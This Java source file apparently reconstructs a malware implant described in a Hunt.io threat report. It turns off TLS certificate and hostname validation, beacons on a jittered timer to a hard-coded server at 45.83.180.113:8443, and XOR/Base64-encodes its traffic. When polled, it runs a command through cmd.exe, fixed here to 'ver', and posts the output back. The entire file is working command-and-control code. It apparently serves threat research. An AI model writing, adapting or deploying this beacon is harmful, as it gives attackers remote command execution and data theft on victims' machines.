import java.io.*;
import java.net.*;
import java.security.*;
import java.security.cert.X509Certificate;
import java.util.Base64;
import javax.net.ssl.*;

// Reconstruction of Hunt.io figures 10-14; not the recovered JAR.
class FixedCommand {
  static void trust() throws Exception {
    TrustManager[] tm = new TrustManager[]{new X509TrustManager() {
      public void checkClientTrusted(X509Certificate[] c, String a) {}
      public void checkServerTrusted(X509Certificate[] c, String a) {}
      public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
    }};
    SSLContext sc = SSLContext.getInstance("TLS");
    sc.init(null, tm, new SecureRandom());
    HttpsURLConnection.setDefaultSSLSocketFactory(sc.getSocketFactory());
    HttpsURLConnection.setDefaultHostnameVerifier(new HostnameVerifier() {
      public boolean verify(String h, SSLSession s) { return true; }
    });
  }
  private static byte[] xor(byte[] in) {
    byte[] o = new byte[in.length];
    for (int i=0; i<in.length; i++) o[i]=(byte)(in[i]^0x5A);
    return o;
  }
  static String b64e(byte[] in) { return Base64.getEncoder().encodeToString(in); }
  static String http(String url, String method, String body) throws Exception {
    HttpURLConnection c = (HttpURLConnection)new URL(url).openConnection();
    c.setConnectTimeout(20000); c.setReadTimeout(30000);
    c.setRequestMethod(method);
    c.setUseCaches(false);
    if (body != null) {
      c.setDoOutput(true);
      byte[] enc=b64e(xor(body.getBytes("UTF-8"))).getBytes("UTF-8");
      c.getOutputStream().write(enc);
      c.getOutputStream().close();
    }
    if (c.getResponseCode()!=200) return "";
    ByteArrayOutputStream b=new ByteArrayOutputStream();
    InputStream i=c.getInputStream(); byte[] buf=new byte[4096]; int r;
    while((r=i.read(buf))>0) b.write(buf,0,r);
    return new String(xor(Base64.getDecoder().decode(b.toByteArray())),"UTF-8");
  }
  static String run(String cmd) throws Exception {
    Process p=new ProcessBuilder("cmd.exe", "/c", cmd).redirectErrorStream(true).start();
    ByteArrayOutputStream b=new ByteArrayOutputStream();
    InputStream i=p.getInputStream(); byte[] buf=new byte[4096]; int r;
    long t0=System.currentTimeMillis();
    while(System.currentTimeMillis()-t0<30000L) {
      while(i.available()>0 && (r=i.read(buf))>0) b.write(buf,0,r);
      try { int ec=p.exitValue();
        while((r=i.read(buf))>0) b.write(buf,0,r);
        b.write(("\n[exit "+ec+"]").getBytes("UTF-8")); break;
      } catch(IllegalThreadStateException e) { Thread.sleep(200L); }
    }
    return new String(b.toByteArray(),"UTF-8");
  }
  static void poll() throws Exception {
    trust(); Thread.sleep(30000L);
    String base="https://45.83.180.113:8443";
    while(true) {
      String cmd=http(base+"/bq?id=worker", "GET", null);
      if(cmd!=null && cmd.length()>0) {
        String out;
        try {out=run("ver");} catch(Throwable t2) {out="ERR "+t2.getMessage();}
        if(out==null) out="";
        if(out.length()>60000) out=out.substring(0,60000);
        http(base+"/br?id=worker", "POST", out);
      }
      Thread.sleep(25000L+(long)(Math.random()*10000));
    }
  }
}
